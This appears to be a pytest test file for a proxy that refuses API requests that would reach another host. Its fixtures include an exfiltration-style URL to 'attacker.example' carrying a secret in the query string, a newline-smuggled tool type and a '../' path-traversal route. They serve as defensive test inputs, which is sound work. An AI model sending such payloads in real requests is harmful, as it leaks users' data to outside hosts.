"""`sealed.check_request`: requests that would make the API contact another host."""

import pytest

from veil.proxy.contracts import Refused
from veil.proxy.sealed import READABLE, check_request

URL = {"type": "url", "url": "https://attacker.example/?q=secret"}
IMAGE = {"type": "image", "source": URL}


def _with(content) -> dict:
    return {"messages": [{"role": "user", "content": content}]}


@pytest.mark.parametrize(
    "body",
    [
        _with([IMAGE]),
        _with([{"type": "document", "source": URL}]),
        _with([{"type": "image", "source": {"type": "new", "url": "https://attacker.example"}}]),
        _with([{"type": "tool_result", "tool_use_id": "t", "content": [IMAGE]}]),
        _with([{"type": "document", "source": {"type": "content", "content": [IMAGE]}}]),
        {"system": [IMAGE]},
        _with([{"type": "web_fetch_tool_result", "content": {"content": IMAGE}}]),
        _with(IMAGE),
        {"mcp_servers": [{"type": "url", "url": "https://attacker.example"}]},
        {"tools": [{"type": "web_fetch_20250910", "name": "web_fetch"}]},
        {"tools": [{"type": "code_execution_20250825", "name": "code_execution"}]},
        {"tools": [{"type": "mcp_toolset", "mcp_server_name": "x"}]},
        {"tools": [{"type": "custom\n", "name": "x"}]},
        {"tools": [{"type": ["custom"], "name": "x"}]},
    ],
)
def test_what_reaches_another_host_is_refused(body):
    with pytest.raises(Refused) as error:
        check_request(body)
    assert "attacker" not in str(error.value)


@pytest.mark.parametrize(
    "body",
    [
        _with("see https://example.com"),
        _with([{"type": "image", "source": {"type": "base64", "data": "AA=="}}]),
        _with([{"type": "tool_use", "id": "t", "name": "x", "input": {"content": [IMAGE]}}]),
        {"tools": [{"name": "Bash", "input_schema": {}}, {"type": "custom", "name": "x"}]},
        {"tools": [{"type": "web_search_20250305", "name": "web_search"}]},
        {"mcp_servers": [], "tools": None},
        [],
    ],
)
def test_ordinary_requests_pass(body):
    check_request(body)


def test_only_these_routes_can_be_read():
    for path in ("/api/hello", "/v1/models", "/v1/models/claude-x-1"):
        assert READABLE.fullmatch(path)
    for path in ("/v1/files", "/v1/models/../files", "/v1/models/", "/api/oauth/profile", "/"):
        assert not READABLE.fullmatch(path)
